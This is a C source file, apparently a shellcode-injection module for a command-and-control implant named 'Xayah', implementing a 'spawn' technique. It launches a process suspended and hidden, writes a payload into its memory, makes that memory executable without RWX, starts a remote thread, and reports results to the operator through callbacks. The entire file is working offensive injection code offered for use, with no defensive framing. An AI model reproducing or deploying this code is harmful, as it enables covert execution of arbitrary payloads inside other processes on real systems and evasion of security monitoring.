/*
 * Spawn technique PIC for Xayah shellcode-load (technique=spawn).
 * CREATE_SUSPENDED -> inject -> ResumeThread. Never RWX.
 */

#include <SpawnTech.h>

static void sc_copy(void *d, const void *s, unsigned n)
{
    unsigned char *dd = (unsigned char *)d;
    const unsigned char *ss = (const unsigned char *)s;
    unsigned i;
    for (i = 0; i < n; i++)
        dd[i] = ss[i];
}

#define SEC(s) __attribute__((section(".text$" #s)))

static DWORD InjectPid(
    XINJECT_API *Api,
    DWORD Pid,
    PVOID Payload,
    SIZE_T Size,
    UINT64 Offset
) {
    HANDLE Process = NULL;
    HANDLE Thread = NULL;
    CLIENT_ID Client = { 0 };
    OBJECT_ATTRIBUTES ObjAttr = { 0 };
    NTSTATUS NtStatus;
    DWORD Status = 0;
    PVOID Memory = NULL;
    SIZE_T Region = Size;
    SIZE_T Written = 0;
    ULONG OldProt = 0;
    PVOID ProtBase;
    SIZE_T ProtSize;

    InitializeObjectAttributes(&ObjAttr, NULL, 0, NULL, NULL);
    Client.UniqueProcess = (HANDLE)(ULONG_PTR)Pid;
    Client.UniqueThread = NULL;

    NtStatus = Api->NtOpenProcess(&Process, PROCESS_ALL_ACCESS, &ObjAttr, &Client);
    if (!NT_SUCCESS(NtStatus))
        return 1;

    NtStatus = Api->NtAllocateVirtualMemory(
        Process, &Memory, 0, &Region, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(NtStatus) || !Memory) {
        Status = 1;
        goto DONE;
    }

    Written = Size;
    NtStatus = Api->NtWriteVirtualMemory(Process, Memory, Payload, Size, &Written);
    if (!NT_SUCCESS(NtStatus)) {
        Status = 1;
        goto DONE;
    }

    ProtBase = Memory;
    ProtSize = Size;
    NtStatus = Api->NtProtectVirtualMemory(
        Process, &ProtBase, &ProtSize, PAGE_EXECUTE_READ, &OldProt);
    if (!NT_SUCCESS(NtStatus)) {
        Status = 1;
        goto DONE;
    }

    NtStatus = Api->NtCreateThreadEx(
        &Thread, THREAD_ALL_ACCESS, NULL, Process,
        (PVOID)((unsigned char *)Memory + (SIZE_T)Offset),
        NULL, 0, 0, 0, 0, NULL);
    if (!NT_SUCCESS(NtStatus))
        Status = 1;

DONE:
    if (Status && Memory) {
        SIZE_T Zero = 0;
        Api->NtFreeVirtualMemory(Process, &Memory, &Zero, MEM_RELEASE);
    }
    if (Thread)
        Api->NtClose(Thread);
    if (Process)
        Api->NtClose(Process);
    return Status;
}

SEC(B) DWORD SpawnEntry(
    XSPAWN_API *Api,
    char *SpawnTo,
    DWORD SpawnToLen,
    BOOL x64,
    PVOID Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID Argv,
    SIZE_T Argc,
    DWORD Flags
) {
    STARTUPINFOA Si = { sizeof(STARTUPINFOA) };
    PROCESS_INFORMATION Pi = { 0 };
    char *App = SpawnTo;
    DWORD Status = 0;

    (void)x64;
    (void)Argv;
    (void)Argc;
    (void)Flags;

    if (!Api || !Payload || Size == 0 || Offset >= Size)
        return 1;
    if (!Api->CreateProcessA || !Api->ResumeThread)
        return 1;
    if (!App || SpawnToLen == 0) {
        if (Api->Inject.TransmitPrintf)
            Api->Inject.TransmitPrintf(XAYAH_CB_ERROR, "tech-spawn: empty path", 22);
        return 1;
    }
    if (SpawnToLen >= MAX_PATH) {
        if (Api->Inject.TransmitPrintf)
            Api->Inject.TransmitPrintf(XAYAH_CB_ERROR, "tech-spawn: path too long", 25);
        return 1;
    }
    {
        char pathBuf[MAX_PATH];
        if (SpawnToLen > 0 && App[SpawnToLen - 1] == '\0') {
            unsigned i;
            for (i = 0; i < SpawnToLen && App[i]; i++)
                pathBuf[i] = App[i];
            pathBuf[i] = '\0';
        } else {
            sc_copy(pathBuf, App, SpawnToLen);
            pathBuf[SpawnToLen] = '\0';
        }
        App = pathBuf;
    }

    if (!Api->CreateProcessA(
            App, NULL, NULL, NULL, FALSE,
            CREATE_SUSPENDED | CREATE_NO_WINDOW,
            NULL, NULL, &Si, &Pi)) {
        if (Api->Inject.TransmitPrintf)
            Api->Inject.TransmitPrintf(XAYAH_CB_ERROR, "tech-spawn: create failed", 26);
        return 1;
    }

    Status = InjectPid(&Api->Inject, Pi.dwProcessId, Payload, Size, Offset);
    if (Status != 0) {
        if (Api->Inject.TransmitPrintf)
            Api->Inject.TransmitPrintf(XAYAH_CB_ERROR, "tech-spawn: inject failed", 25);
        goto DONE;
    }

    if (Api->ResumeThread(Pi.hThread) == (DWORD)-1) {
        if (Api->Inject.TransmitPrintf)
            Api->Inject.TransmitPrintf(XAYAH_CB_ERROR, "tech-spawn: resume failed", 25);
        Status = 1;
    } else if (Api->Inject.TransmitPrintf) {
        Api->Inject.TransmitPrintf(XAYAH_CB_GOOD, "tech-spawn: started", 19);
    }

DONE:
    if (Pi.hThread)
        Api->Inject.NtClose(Pi.hThread);
    if (Pi.hProcess)
        Api->Inject.NtClose(Pi.hProcess);
    return Status;
}